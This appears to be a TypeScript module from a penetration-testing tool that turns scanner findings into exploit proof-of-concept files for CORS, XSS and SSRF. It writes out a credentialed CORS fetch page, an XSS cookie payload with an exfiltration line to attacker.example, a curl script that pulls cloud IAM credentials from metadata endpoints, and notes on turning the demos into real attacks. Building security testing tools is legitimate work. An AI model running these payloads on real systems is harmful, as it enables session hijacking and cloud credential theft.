// MANINY DIGITAL - Automated Kill-Chain Synthesizer
// Detects logical attack combinations and generates deployable PoCs.
// SAFETY: Never executes. Generates artifacts for manual review only.

import { mkdirSync, writeFileSync, existsSync } from 'node:fs';
import { join } from 'node:path';
import { homedir } from 'node:os';
import { createHash } from 'node:crypto';
import type { Finding } from '../types.js';

export interface KillChain {
  id: string;
  name: string;
  severity: 'critical' | 'high' | 'medium';
  impact: string;
  findingIds: string[];
  weaponType: 'html' | 'bash' | 'python';
  weaponContent: string;
  weaponPath: string;
  deployInstructions: string[];
}

const CHAIN_DIR = join(homedir(), '.maniny', 'chains');

function ensureDir(): void {
  if (!existsSync(CHAIN_DIR)) mkdirSync(CHAIN_DIR, { recursive: true });
}

function chainId(findingIds: string[]): string {
  return createHash('sha256')
    .update([...findingIds].sort().join('|'))
    .digest('hex')
    .slice(0, 8);
}

function writeWeapon(id: string, ext: string, content: string): string {
  ensureDir();
  const path = join(CHAIN_DIR, `chain-${id}.${ext}`);
  writeFileSync(path, content, 'utf-8');
  return path;
}

function sameHost(url1: string, url2: string): boolean {
  try { return new URL(url1).host === new URL(url2).host; }
  catch { return false; }
}

// Chain 1: CORS Misconfiguration + Auth = Session Data Theft
function detectCorsChains(findings: Finding[]): KillChain[] {
  const out: KillChain[] = [];
  const cors = findings.filter(f => f.category === 'cors');
  const authed = findings.filter(f => f.category === 'auth' || f.category === 'injection');

  for (const c of cors) {
    const a = authed.find(x => sameHost(x.url, c.url));
    if (!a) continue;
    const ids = [c.id, a.id];
    const id = chainId(ids);

    const weapon = `<!DOCTYPE html>
<html><head><title>MANINY Kill-Chain PoC</title></head>
<body>
<h1>MANINY: CORS + Auth Chain</h1>
<p>Target: <code>${new URL(c.url).host}</code></p>
<p>Log in as victim, then open this file.</p>
<pre id="out">Loading...</pre>
<script>
fetch('${c.url}', { credentials: 'include' })
  .then(r => r.text())
  .then(d => {
    document.getElementById('out').textContent =
      'RESPONSE LENGTH: ' + d.length + ' bytes\\n\\n' +
      'SAMPLE:\\n' + d.substring(0, 800);
  })
  .catch(e => document.getElementById('out').textContent = 'Blocked: ' + e);
</script>
</body></html>`;

    out.push({
      id,
      name: 'CORS + Auth -> Authenticated Data Theft',
      severity: 'critical',
      impact: 'Any logged-in user visiting a malicious page will leak their authenticated session data.',
      findingIds: ids,
      weaponType: 'html',
      weaponContent: weapon,
      weaponPath: writeWeapon(id, 'html', weapon),
      deployInstructions: [
        `1. Log in to ${new URL(c.url).host} as a victim.`,
        `2. Open: ${join(CHAIN_DIR, 'chain-' + id + '.html')}`,
        `3. If data renders -> CORS is exploitable.`,
        `4. Real attack: replace display with fetch() to attacker server.`,
      ],
    });
  }
  return out;
}

// Chain 2: XSS + Session = Cookie Hijack
function detectXssChains(findings: Finding[]): KillChain[] {
  const out: KillChain[] = [];
  const xss = findings.filter(f =>
    f.title.toLowerCase().includes('xss')
  );

  for (const x of xss) {
    const id = chainId([x.id]);
    const weapon = `<!DOCTYPE html>
<html><head><title>MANINY XSS PoC</title></head>
<body>
<h1>MANINY: XSS -> Session Hijack</h1>
<p>Inject this payload into: <code>${x.url}</code></p>
<pre>&lt;img src=x onerror="document.body.innerHTML+='&lt;pre&gt;COOKIES:'+document.cookie+'&lt;/pre&gt;'"&gt;</pre>
<p><strong>Impact:</strong> Any visitor's session cookie becomes attacker-accessible.</p>
<p><strong>Real attack:</strong> Replace onerror with:</p>
<pre>new Image().src='https://attacker.example/leak?c='+document.cookie</pre>
</body></html>`;

    out.push({
      id,
      name: 'XSS -> Session Token Hijack',
      severity: 'critical',
      impact: 'Attacker can steal cookies from any user who visits the malicious URL.',
      findingIds: [x.id],
      weaponType: 'html',
      weaponContent: weapon,
      weaponPath: writeWeapon(id, 'html', weapon),
      deployInstructions: [
        `1. Deploy the payload from the HTML file to: ${x.url}`,
        `2. Load the URL as a test user.`,
        `3. Verify cookies appear in the rendered page.`,
        `4. Replace display with exfil fetch() for real impact.`,
      ],
    });
  }
  return out;
}

// Chain 3: SSRF + Cloud = IAM Credential Extraction
function detectSsrfChains(findings: Finding[]): KillChain[] {
  const out: KillChain[] = [];
  const ssrf = findings.filter(f => f.category === 'ssrf');

  for (const s of ssrf) {
    const id = chainId([s.id]);
    const weapon = `#!/bin/bash
# MANINY Kill-Chain: SSRF -> Cloud Metadata
# SAFE: prints metadata locally, does NOT exfiltrate.

TARGET="${s.url}"

echo "[*] AWS IMDSv1"
curl -s --max-time 5 "\${TARGET}?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

echo ""
echo "[*] GCP Metadata"
curl -s --max-time 5 -H "Metadata-Flavor: Google" \\
  "\${TARGET}?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/"

echo ""
echo "[*] Azure IMDS"
curl -s --max-time 5 -H "Metadata: true" \\
  "\${TARGET}?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01"

echo ""
echo "[!] If credentials return, DO NOT USE THEM. Report immediately."
`;

    out.push({
      id,
      name: 'SSRF -> Cloud IAM Credential Extraction',
      severity: 'critical',
      impact: 'Attacker can pivot from the web app into AWS/GCP/Azure infrastructure.',
      findingIds: [s.id],
      weaponType: 'bash',
      weaponContent: weapon,
      weaponPath: writeWeapon(id, 'sh', weapon),
      deployInstructions: [
        `1. Review: ${join(CHAIN_DIR, 'chain-' + id + '.sh')}`,
        `2. Run ONLY against authorized targets: bash chain-${id}.sh`,
        `3. If credentials are exposed, stop and report immediately.`,
        `4. Never use extracted credentials for lateral movement.`,
      ],
    });
  }
  return out;
}

export function synthesizeKillChains(findings: Finding[]): KillChain[] {
  if (!findings || findings.length === 0) return [];

  const chains = [
    ...detectCorsChains(findings),
    ...detectXssChains(findings),
    ...detectSsrfChains(findings),
  ];

  const unique = chains.filter((c, i, arr) =>
    arr.findIndex(x => x.id === c.id) === i
  );

  if (unique.length > 0) {
    process.stderr.write(`[kill-chain] Synthesized ${unique.length} attack chain(s) -> ${CHAIN_DIR}\n`);
    for (const c of unique) {
      process.stderr.write(`[kill-chain]   * ${c.severity.toUpperCase()} - ${c.name} (${c.id})\n`);
    }
  }
  return unique;
}
